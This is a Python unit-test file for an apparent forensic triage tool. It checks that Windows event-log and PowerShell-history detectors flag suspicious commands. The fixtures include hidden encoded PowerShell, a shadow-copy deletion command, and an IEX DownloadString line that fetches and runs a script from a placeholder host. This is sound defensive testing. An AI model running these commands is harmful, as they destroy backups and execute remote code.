"""Suspicious commands as Windows records them: the program with its path and ``.exe``, other options before the telling one."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from rapidtriage.artifacts.windows.eventlog import WindowsEventLogProvider
from rapidtriage.artifacts.windows.execution import WindowsExecutionProvider

PAYLOAD = "SQBFAFgAIAAoAE4AZQB3AC0ATwBi"
HIDDEN = {
    r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoP -W Hidden -Enc ' + PAYLOAD: "powershell -enc",
    f"powershell.exe -nop -e {PAYLOAD}": "powershell -enc",
    f"pwsh -ec {PAYLOAD}": "powershell -enc",
    "powershell.exe -enc ZABpAHIA": "powershell -enc",
    r'"C:\Windows\System32\vssadmin.exe" delete shadows /all': "vssadmin delete shadows",
}
ORDINARY = ("powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\inventory-of-computers.ps1", "vssadmin.exe list shadows")
OTHER_PROGRAMS = (
    "wsl.exe -e /usr/local/bin/backup",
    "git grep -e configurationmanager",
    "docker run -e SPRINGPROFILESACTIVE=production app",
    "helm upgrade app -e productionenvironment",
    f"powershell.exe -File C:\\scripts\\run.ps1 -e {PAYLOAD}",
    f"powershell.exe docker run -e {PAYLOAD}",
    "powershell.exe -e configurationmanager",
)


class CommandTermTests(unittest.TestCase):
    def setUp(self) -> None:
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name)

    def detections(self, events: list[dict[str, str]]) -> dict[int, set[str]]:
        (self.root / "events.json").write_text(json.dumps([{"Channel": "Security", **event} for event in events]), encoding="utf-8")
        found: dict[int, set[str]] = {index: set() for index in range(len(events))}
        for record in WindowsEventLogProvider().collect(self.root):
            if record.artifact_type == "eventlog-detection":
                found[record.details["source_index"]].add(record.details["rule"]["id"])
        return found

    def test_created_processes(self) -> None:
        found = self.detections([{"EventID": "4688", "CommandLine": command} for command in (*HIDDEN, *ORDINARY)])
        rules = {"powershell -enc": {"RT-EVTX-PS-ENCODED"}, "vssadmin delete shadows": {"RT-EVTX-VSC-DELETION"}}
        self.assertEqual(list(found.values()), [*(rules[term] for term in HIDDEN.values()), set(), set()])

    def test_option_of_another_program(self) -> None:
        parent = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        found = self.detections([{"EventID": "4688", "CommandLine": command, "ParentProcessName": parent} for command in OTHER_PROGRAMS])
        self.assertEqual(set().union(*found.values()), set())

    def test_download_that_is_run_at_once(self) -> None:
        block = "IEX(New-Object Net.WebClient).DownloadString('http://example.test/a.ps1')"
        [rules] = self.detections([{"EventID": "4688", "CommandLine": f"powershell -c {block}"}]).values()
        self.assertEqual(rules, {"RT-EVTX-PS-ENCODED"})

    def test_member_added_to_a_universal_group(self) -> None:
        """4756: Enterprise Admins and Schema Admins are universal groups."""
        [rules] = self.detections([{"EventID": "4756", "TargetUserName": "Enterprise Admins", "SubjectUserName": "alice"}]).values()
        self.assertEqual(rules, {"RT-EVTX-GROUP-MEMBER-ADDED"})

    def test_typed_commands(self) -> None:
        history = self.root / "Users/alice/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt"
        history.parent.mkdir(parents=True)
        history.write_text("\n".join((*HIDDEN, *ORDINARY)), encoding="utf-8")
        flags = [
            record.details["risk_flags"]
            for record in WindowsExecutionProvider().collect(self.root)
            if record.artifact_type == "powershell-history-command"
        ]
        self.assertEqual(flags, [*([f"suspicious-command:{term}"] for term in HIDDEN.values()), [], []])


if __name__ == "__main__":
    unittest.main()
